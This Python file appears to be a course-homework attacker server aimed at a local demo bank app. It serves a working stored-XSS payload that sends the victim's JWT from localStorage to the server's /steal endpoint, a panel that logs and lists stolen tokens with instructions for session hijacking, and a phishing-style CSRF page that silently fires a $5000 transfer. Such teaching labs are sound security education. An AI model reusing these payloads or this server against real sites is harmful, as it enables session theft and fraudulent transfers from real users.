#!/usr/bin/env python3
"""
Attacker ("eval") server for Security Homework 8 - lecture deck sec_N4
(slides 15, 42, 89, 91). This is the malicious site "a.com" in the threat
model: the victim visits it while logged into OpenBank, and it runs code "as
the victim".

It serves two attacks against the OpenBank demo app:

  XSS / token theft (slides 88-89)
    The victim opens their OpenBank transaction history, which contains a
    transfer whose "note" an attacker set to an XSS payload. In the vulnerable
    build that payload runs and sends the victim's JWT (read from
    localStorage) to  /steal  here. This server stores every stolen token and
    lists them on its home page - and returns the "cookie monster" image so
    the injected <img> loads cleanly.

  CSRF (slides 90-93)
    /evil.html is a trap page that silently fires a GET money-transfer at
    OpenBank's cookie-authenticated demo endpoint, plus a drag-to-bookmark
    "clickable shortcut", moving the victim's money to Dr. Evil.

Run:   python3 attacker_server.py      (listens on http://localhost:8666)

Targets (defaults):   OpenBank frontend  http://localhost:5173
                      OpenBank backend   http://localhost:9090
"""

import json
import os
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

HOST, PORT = "localhost", 8666
BACKEND = os.environ.get("OPENBANK_BACKEND", "http://localhost:9090")
DATA_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "loot")
STOLEN_FILE = os.path.join(DATA_DIR, "stolen.json")
LOCK = threading.Lock()

COOKIE_MONSTER_SVG = """<svg xmlns="http://www.w3.org/2000/svg" width="220" height="220" viewBox="0 0 220 220">
<circle cx="110" cy="110" r="100" fill="#3aa0e0"/>
<circle cx="78" cy="82" r="30" fill="#fff"/><circle cx="142" cy="82" r="30" fill="#fff"/>
<circle cx="78" cy="86" r="13" fill="#111"/><circle cx="142" cy="86" r="13" fill="#111"/>
<path d="M55 140 q55 55 110 0 q-20 38 -55 38 q-35 0 -55 -38 Z" fill="#111"/>
<circle cx="165" cy="150" r="22" fill="#caa25a"/>
<circle cx="158" cy="143" r="3" fill="#6b4f1d"/><circle cx="172" cy="152" r="3" fill="#6b4f1d"/>
<circle cx="163" cy="158" r="3" fill="#6b4f1d"/>
<text x="110" y="208" font-family="Arial" font-size="14" fill="#fff" text-anchor="middle">COOKIE MONSTER</text>
</svg>"""


def load_stolen():
    try:
        with open(STOLEN_FILE, encoding="utf-8") as f:
            return json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        return []


def save_stolen(items):
    os.makedirs(DATA_DIR, exist_ok=True)
    with open(STOLEN_FILE, "w", encoding="utf-8") as f:
        json.dump(items, f, ensure_ascii=False, indent=2)


# The payload goes in a transfer's NOTE field on OpenBank. Because OpenBank's
# vulnerable history renders the note with innerHTML, the <img onerror> runs.
# (A bare <script> tag inserted via innerHTML does NOT execute, so we use an
# <img>/<svg> event handler - this is the real-world technique.)
A = f"http://{HOST}:{PORT}"
PAYLOAD_ALERT = '<img src=x onerror="alert(\'XSS on OpenBank\')">'
PAYLOAD_STEAL = ('<img src=x onerror="new Image().src=\''
                 + A + '/steal?t=\'+encodeURIComponent(localStorage.getItem(\'token\'))">')

PAYLOADS_PAGE = f"""<!doctype html><html><head><meta charset="utf-8">
<style>body{{font-family:system-ui;max-width:780px;margin:30px auto;padding:0 16px}}
pre{{background:#0f172a;color:#e2e8f0;padding:12px;border-radius:8px;white-space:pre-wrap;word-break:break-all}}</style>
</head><body>
<h2>XSS payloads - paste into an OpenBank transfer "Note / Reason" field</h2>
<p>Send a transfer (any small amount) to the victim account; put one of these in
the <b>Note</b> field. When the victim opens <b>Transaction History</b>, it runs.</p>

<h3>1. Proof it executes (slide 88)</h3>
<pre>{PAYLOAD_ALERT.replace("<","&lt;")}</pre>

<h3>2. Steal the JWT from localStorage and exfiltrate it (slide 89)</h3>
<pre>{PAYLOAD_STEAL.replace("<","&lt;")}</pre>

<p>After the victim views their history, open <a href="/">the attacker home page</a>
to see the stolen token. Paste that token into localStorage['token'] in the
attacker's own browser to hijack the victim's session.</p>
</body></html>"""


class Handler(BaseHTTPRequestHandler):
    server_version = "EvilCorp/1.0"

    def log_message(self, fmt, *args):
        print("[attacker] " + (fmt % args))

    def _send(self, body, status=200, ctype="text/html; charset=utf-8"):
        data = body.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        if u.path == "/steal":
            token = q.get("t", [""])[0]
            ref = self.headers.get("Referer", "?")
            with LOCK:
                items = load_stolen()
                items.append({"token": token, "from": ref})
                save_stolen(items)
            print(f"[attacker] STOLE JWT: {token[:40]}... (from {ref})")
            self._send(COOKIE_MONSTER_SVG, ctype="image/svg+xml")
        elif u.path in ("/cookie-monster.svg", "/cookie-monster"):
            self._send(COOKIE_MONSTER_SVG, ctype="image/svg+xml")
        elif u.path == "/payloads":
            self._send(PAYLOADS_PAGE)
        elif u.path == "/evil.html":
            self._evil_page()
        elif u.path == "/":
            self._index()
        else:
            self._send("<h1>404</h1>", 404)

    def _index(self):
        items = load_stolen()
        rows = "\n".join(
            f"<tr><td>#{i+1}</td><td style='word-break:break-all'><code>{s['token']}</code></td>"
            f"<td>{s['from']}</td></tr>"
            for i, s in enumerate(items)
        ) or '<tr><td colspan="3"><i>No tokens stolen yet. Plant the XSS payload in a transfer note.</i></td></tr>'
        self._send(f"""<!doctype html><html><head><meta charset="utf-8">
          <style>body{{font-family:system-ui;max-width:820px;margin:30px auto;padding:0 16px;color:#111}}
          table{{border-collapse:collapse;width:100%}}td,th{{border:1px solid #ccc;padding:6px;font-size:13px}}</style>
          </head><body>
          <h1 style="color:#b00">EvilCorp control panel</h1>
          <img src="/cookie-monster.svg" width="140">
          <h2>Stolen OpenBank session tokens (JWT)</h2>
          <table><tr><th>#</th><th>token</th><th>stolen from</th></tr>{rows}</table>
          <p style="margin-top:18px"><a href="/payloads">XSS payloads</a> &nbsp;|&nbsp;
             <a href="/evil.html">CSRF trap page</a></p>
          <p>A stolen JWT pasted into <code>localStorage['token']</code> in the attacker's browser
             hijacks the victim's logged-in OpenBank session.</p>
          </body></html>""")

    def _evil_page(self):
        transfer_url = f"{BACKEND}/api/demo/csrf/transfer?to=dr-evil-666&amount=5000"
        safe = transfer_url  # same string; shown to the user as the shortcut
        self._send(f"""<!doctype html><html><head><meta charset="utf-8">
          <style>body{{font-family:system-ui;max-width:720px;margin:40px auto;padding:0 16px;color:#111}}</style>
          </head><body>
          <h1>Win a FREE iPhone!</h1>
          <p>Click the button below to claim your prize:</p>

          <!-- CSRF payload: on load, silently fire a GET transfer at the bank.
               It works because the victim is logged in and the browser attaches
               the OpenBank demo session cookie automatically to this request. -->
          <img src="{transfer_url}" width="0" height="0" alt="" referrerpolicy="no-referrer">

          <p><a href="{transfer_url}"
                style="font-size:22px;padding:14px 22px;background:#1850c4;color:#fff;
                       border-radius:10px;text-decoration:none">CLAIM YOUR PRIZE</a></p>

          <p style="margin-top:20px;color:#555">For the assignment's "clickable shortcut":
             drag this link to your bookmarks bar, then click it while logged into the
             OpenBank CSRF demo:<br>
             <a href="{safe}">OpenBank prize</a></p>

          <p style="color:#b00">(Behind the scenes this transfers $5000 to Dr. Evil,
             account <code>dr-evil-666</code>.)</p>
          </body></html>""")


def main():
    srv = ThreadingHTTPServer((HOST, PORT), Handler)
    print(f"EvilCorp attacker server on http://{HOST}:{PORT}  (targets backend {BACKEND})")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\nbye")


if __name__ == "__main__":
    main()
